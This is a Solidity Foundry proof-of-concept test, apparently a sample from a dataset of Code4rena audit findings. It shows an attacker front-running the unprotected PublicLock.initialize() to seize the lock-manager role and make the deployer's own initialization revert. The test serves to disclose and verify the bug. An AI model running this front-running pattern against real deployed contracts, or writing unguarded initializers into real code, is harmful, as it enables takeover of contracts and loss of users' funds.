// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-11-unlock__M8
// Bug: PublicLock.initialize() has no access control and no constructor disabling initializers on the implementation contract.
// Test shows: an arbitrary attacker can call initialize() first, gaining lock manager role and causing the legitimate deployer's initialize() call to revert.

pragma solidity ^0.8.4;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-11-unlock/M8_PublicLock.sol";

contract PublicLock_poc is Test {
    PublicLock publicLock;
    address deployer = address(0x1111);
    address attacker = address(0xBEEF);

    function setUp() public {
        vm.prank(deployer);
        publicLock = new PublicLock();
    }

    function test_initialize_hijackAndBrickReinit() public {
        assertFalse(publicLock.isLockManager(attacker));
        assertFalse(publicLock.isLockManager(deployer));

        // Attacker front-runs initialization with arbitrary parameters
        vm.prank(attacker);
        publicLock.initialize(
            payable(attacker),
            365 days,
            address(0),
            0.1 ether,
            100,
            "HijackedLock"
        );

        // Attacker is now lock manager and metadata is set
        assertTrue(publicLock.isLockManager(attacker));
        assertEq(publicLock.name(), "HijackedLock");

        // Legitimate deployer's initialization attempt is now bricked
        vm.prank(deployer);
        vm.expectRevert(bytes("Initializable: contract is already initialized"));
        publicLock.initialize(
            payable(deployer),
            30 days,
            address(0),
            1 ether,
            10,
            "LegitLock"
        );

        assertFalse(publicLock.isLockManager(deployer));
    }
}
